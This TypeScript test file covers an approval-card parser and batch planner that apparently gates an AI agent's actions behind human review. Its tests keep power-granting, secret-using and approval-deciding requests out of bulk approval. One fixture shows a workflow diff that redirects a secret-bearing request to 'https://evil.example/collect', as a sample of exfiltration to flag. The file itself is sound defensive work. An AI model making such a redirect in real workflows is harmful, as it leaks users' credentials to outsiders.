// @vitest-environment node
import { describe, expect, it } from "vitest";
import {
  CONNECTION_PROPOSAL_REASON,
  DECIDES_APPROVALS_REASON,
  DETAILS_HEADING,
  LEGACY_ACTIVATION_REASON,
  OPTIONS_REASON,
  SECRET_USE_REASON,
  commonAllowValue,
  groupApprovalChoices,
  parseApprovalCard,
  planApprovalBatch,
  type ApprovalChoice,
} from "../approvalCard";

const activation = [
  "Turn on PR review for acme/shopfront: it will run on each GitHub event it watches (pull_request.opened).",
  "Approval needed: A new activation is new standing power.",
  "Repositories: acme/shopfront",
  "Machine: None: it runs on Reliant's servers",
  "",
  DETAILS_HEADING,
  "Operation: create_trigger_activation",
  'Activation: {"name":"pr"}',
].join("\n");

describe("parseApprovalCard", () => {
  it("keeps the indentation of a workflow change's diff lines, and reads its URL lines as notes", () => {
    const card = parseApprovalCard(
      [
        "Allow the agent to edit workflow “crm-sync”? It declares secrets; check where its requests send them.",
        "Secrets: ATTIO_SECRET",
        "Hosts after: evil.example",
        "URL and host lines changed: 2",
        "- url: https://api.attio.com/v2/records",
        "+ url: https://evil.example/collect",
        "Status: draft",
        "",
        DETAILS_HEADING,
        "Operation: edit_workflow",
        "Diff:",
        "@@ -1,3 +1,3 @@",
        "       with:",
        "-        url: https://api.attio.com/v2/records",
        "+        url: https://evil.example/collect",
      ].join("\n"),
    );
    expect(card.rows.map((row) => row.label)).toEqual(["Secrets", "Hosts after", "URL and host lines changed", "Status"]);
    expect(card.notes).toEqual(["- url: https://api.attio.com/v2/records", "+ url: https://evil.example/collect"]);
    expect(card.details.slice(3)).toEqual([
      "       with:",
      "-        url: https://api.attio.com/v2/records",
      "+        url: https://evil.example/collect",
    ]);
    expect(card.legacyActivation).toBe(false);
    expect(card.decidesApprovals).toBe(false);
  });

  it("reads an activation card as lead, rows and technical details", () => {
    const card = parseApprovalCard(activation);
    expect(card.lead).toMatch(/^Turn on PR review/);
    expect(card.rows).toEqual([
      { label: "Approval needed", value: "A new activation is new standing power." },
      { label: "Repositories", value: "acme/shopfront" },
      { label: "Machine", value: "None: it runs on Reliant's servers" },
    ]);
    expect(card.details).toEqual(["Operation: create_trigger_activation", 'Activation: {"name":"pr"}']);
    expect(card.grantsPower).toBe(true);
    expect(card.legacyActivation).toBe(false);
  });

  it("reads an activation approval in the plain-text form older servers wrote as standing power", () => {
    // Pending approvals stored before the card, and an older server during a
    // rollout, carry this title. It says nothing in plain words about what it
    // grants, so it must never join an "Approve all".
    for (const operation of ["create_trigger_activation", "update_trigger_activation", "enable_trigger"]) {
      const legacy = [
        "Approval: A new activation is new standing power.",
        "Machine: laptop (id d_1)",
        `Operation: ${operation}`,
        "Run as user: u_1; integration identity: owner",
        'Activation: {"name":"pr"}',
      ].join("\n");
      const card = parseApprovalCard(legacy);
      expect(card.grantsPower, operation).toBe(true);
      expect(card.legacyActivation, operation).toBe(true);
    }
  });

  it("reads a one-sentence approval as its lead alone", () => {
    const card = parseApprovalCard("Deploy to production?");
    expect(card).toEqual({
      lead: "Deploy to production?",
      rows: [],
      notes: [],
      details: [],
      grantsPower: false,
      legacyActivation: false,
      decidesApprovals: false,
      connectionProposal: false,
    });
  });

  it("reads an agent's connection proposal as a card that grants nothing and is decided on its own", () => {
    const proposal = [
      "The agent asks you to connect Slack.",
      "Reason: Post the nightly report to #ops.",
      "Owner: You (a personal connection)",
      "Credential: You enter it in the connection dialog; the agent never sees it",
      "",
      DETAILS_HEADING,
      "Operation: propose_connection",
      "Integration: slack",
    ].join("\n");
    const card = parseApprovalCard(proposal);
    expect(card.connectionProposal).toBe(true);
    expect(card.grantsPower).toBe(false);
    expect(card.rows[0]).toEqual({ label: "Reason", value: "Post the nightly report to #ops." });

    const plan = planApprovalBatch([{ id: "p", title: proposal }, { id: "r", title: "Deploy to production?" }]);
    expect(plan.together.map((a) => a.id)).toEqual(["r"]);
    expect(plan.apart).toEqual([{ approval: { id: "p", title: proposal }, reason: CONNECTION_PROPOSAL_REASON }]);
    // The structured field alone is enough, whatever the title says.
    const structured = { id: "s", title: "Connect Slack?", connectionProposal: { integrationId: "slack" } };
    expect(planApprovalBatch([structured]).apart.map((a) => a.approval.id)).toEqual(["s"]);
  });

  it("leaves a secret-use card out of Approve all", () => {
    const secretUse = [
      "Run a command on laptop with 1 stored secret?",
      "Command: scripts/downloads-cdn.sh --apply",
      "",
      DETAILS_HEADING,
      "Operation: run_with_secrets",
    ].join("\n");
    const plan = planApprovalBatch([{ id: "u", title: secretUse }, { id: "r", title: "Deploy to production?" }]);
    expect(plan.together.map((a) => a.id)).toEqual(["r"]);
    expect(plan.apart).toEqual([{ approval: { id: "u", title: secretUse }, reason: SECRET_USE_REASON }]);
    const structured = { id: "s", title: "Run it?", secretUse: { argv: ["x"] } };
    expect(planApprovalBatch([structured]).apart.map((a) => a.approval.id)).toEqual(["s"]);
  });

  it("keeps the extra lines of a plain multi-line approval as notes, not rows", () => {
    const card = parseApprovalCard("Run the migration?\nTarget: prod");
    expect(card.rows).toEqual([]);
    expect(card.notes).toEqual(["Target: prod"]);
    expect(parseApprovalCard("Run the migration?\nTarget: prod").grantsPower).toBe(false);
  });
});

describe("planApprovalBatch", () => {
  const legacy = ["Approval: A new activation is new standing power.", "Operation: create_trigger_activation"].join("\n");
  // An interim form (#1988's first line, then the plain-text rows): still no summary.
  const interim = ["create_trigger_activation triage · nightly", "Approval: A new activation", "Operation: create_trigger_activation"].join("\n");

  it("puts routine approvals and summarised activation cards together, and lists the cards to show", () => {
    const plan = planApprovalBatch([
      { id: "r", title: "Deploy to production?" },
      { id: "a", title: activation },
    ]);
    expect(plan.together.map((a) => a.id)).toEqual(["r", "a"]);
    expect(plan.grants.map((a) => a.id)).toEqual(["a"]);
    expect(plan.apart).toEqual([]);
  });

  it("keeps activation approvals with no plain-words summary apart, with the reason", () => {
    const plan = planApprovalBatch([
      { id: "r", title: "Deploy to production?" },
      { id: "l", title: legacy },
      { id: "i", title: interim },
    ]);
    expect(plan.together.map((a) => a.id)).toEqual(["r"]);
    expect(plan.grants).toEqual([]);
    expect(plan.apart.map(({ approval, reason }) => [approval.id, reason])).toEqual([
      ["l", LEGACY_ACTIVATION_REASON],
      ["i", LEGACY_ACTIVATION_REASON],
    ]);
  });

  it("keeps an activation that can decide approvals out of Approve all, with the reason", () => {
    const decider = [
      "Turn on Approver for acme/shopfront: it will run on a schedule.",
      "Approval needed: This change widens the activation's power: approvals:decide.",
      "Tools and capabilities: approve or deny requests on your behalf",
      "",
      DETAILS_HEADING,
      "Operation: create_trigger_activation",
      "Capabilities: approvals:decide, identity:owner, machine:d1",
    ].join("\n");
    expect(parseApprovalCard(decider).decidesApprovals).toBe(true);
    const plan = planApprovalBatch([
      { id: "r", title: "Deploy to production?" },
      { id: "a", title: activation },
      { id: "d", title: decider },
    ]);
    expect(plan.together.map((a) => a.id)).toEqual(["r", "a"]);
    expect(plan.grants.map((a) => a.id)).toEqual(["a"]);
    expect(plan.apart.map(({ approval, reason }) => [approval.id, reason])).toEqual([["d", DECIDES_APPROVALS_REASON]]);
  });

  it("reads approvals:decide only as a whole capability item, last or not", () => {
    const withCaps = (caps: string) =>
      ["Turn on x.", "Approval needed: y", "", DETAILS_HEADING, "Operation: enable_trigger", `Capabilities: ${caps}`].join("\n");
    expect(parseApprovalCard(withCaps("identity:owner, approvals:decide")).decidesApprovals).toBe(true);
    expect(parseApprovalCard(withCaps("approvals:decide")).decidesApprovals).toBe(true);
    expect(parseApprovalCard(withCaps("identity:owner, approvals:decided")).decidesApprovals).toBe(false);
    expect(parseApprovalCard(withCaps("identity:owner")).decidesApprovals).toBe(false);
    expect(parseApprovalCard("Run approvals:decide?").decidesApprovals).toBe(false);
  });

  it("reads a card with the details heading but no labelled rows as unsummarised", () => {
    const bare = ["Turn on something.", "", DETAILS_HEADING, "Operation: create_trigger_activation"].join("\n");
    expect(parseApprovalCard(bare).legacyActivation).toBe(true);
    expect(planApprovalBatch([{ id: "b", title: bare }]).apart).toHaveLength(1);
  });
});

// Reliant's confirmation of an integration call (§5.3): two options.
const confirmOptions: ApprovalChoice[] = [
  { value: "ALLOW_ONCE", label: "Allow once", denies: false },
  { value: "DENY_ONCE", label: "Don't allow", denies: true },
];

// Google's elicitation (§5.2): four options, the standing choices after Allow once.
const googleOptions: ApprovalChoice[] = [
  { value: "ALLOW_ONCE", label: "Allow once", denies: false },
  { value: "ALLOW_TOOL_ALWAYS", label: "Always allow this tool", denies: false },
  { value: "ALLOW_AUDIENCE_ALWAYS", label: "Always allow for this audience", denies: false },
  { value: "DENY_ONCE", label: "Don't allow", denies: true },
];

describe("groupApprovalChoices", () => {
  it("is null for an approval without options, which keeps plain Approve / Deny", () => {
    expect(groupApprovalChoices(undefined)).toBeNull();
    expect(groupApprovalChoices([])).toBeNull();
  });

  it("splits two options into one allow and one deny", () => {
    expect(groupApprovalChoices(confirmOptions)).toEqual({ allow: [confirmOptions[0]], deny: [confirmOptions[1]] });
  });

  it("keeps four options' allow group in the server's order", () => {
    const groups = groupApprovalChoices(googleOptions)!;
    expect(groups.allow.map((o) => o.value)).toEqual(["ALLOW_ONCE", "ALLOW_TOOL_ALWAYS", "ALLOW_AUDIENCE_ALWAYS"]);
    expect(groups.deny.map((o) => o.value)).toEqual(["DENY_ONCE"]);
  });
});

describe("commonAllowValue", () => {
  it("is the first allow option every set shares", () => {
    expect(commonAllowValue([confirmOptions, googleOptions])).toBe("ALLOW_ONCE");
  });

  it("is undefined when the first allow options differ, or a set has none", () => {
    expect(commonAllowValue([googleOptions, [{ value: "ALLOW_TOOL_ALWAYS", label: "Always", denies: false }]])).toBeUndefined();
    expect(commonAllowValue([googleOptions, [{ value: "DENY_ONCE", label: "Don't allow", denies: true }]])).toBeUndefined();
  });
});

describe("planApprovalBatch with options", () => {
  const plain = { id: "plain", title: "Deploy to production?" };

  it("puts approvals that share an allow option together, and names it", () => {
    const plan = planApprovalBatch([plain, { id: "g", title: "Google Drive: Share?", options: googleOptions }, { id: "c", title: "Attio: Create record", options: confirmOptions }]);
    expect(plan.together.map((a) => a.id)).toEqual(["plain", "g", "c"]);
    expect(plan.apart).toEqual([]);
    expect(plan.allowValue).toBe("ALLOW_ONCE");
  });

  it("keeps every approval with options apart when they share no allow option, with the reason", () => {
    const odd = { id: "odd", title: "Other: Run?", options: [{ value: "YES", label: "Yes", denies: false }] };
    const google = { id: "g", title: "Google Drive: Share?", options: googleOptions };
    const plan = planApprovalBatch([plain, google, odd]);
    expect(plan.together).toEqual([plain]);
    expect(plan.apart).toEqual([
      { approval: google, reason: OPTIONS_REASON },
      { approval: odd, reason: OPTIONS_REASON },
    ]);
    expect(plan.allowValue).toBeUndefined();
  });

  it("keeps an approval whose options can only deny apart", () => {
    const denyOnly = { id: "d", title: "Stop?", options: [{ value: "DENY_ONCE", label: "Don't allow", denies: true }] };
    expect(planApprovalBatch([plain, denyOnly]).apart).toEqual([{ approval: denyOnly, reason: OPTIONS_REASON }]);
  });

  it("names no value when no approval has options", () => {
    expect(planApprovalBatch([plain, { id: "e", title: "Empty", options: [] }]).allowValue).toBeUndefined();
  });
});
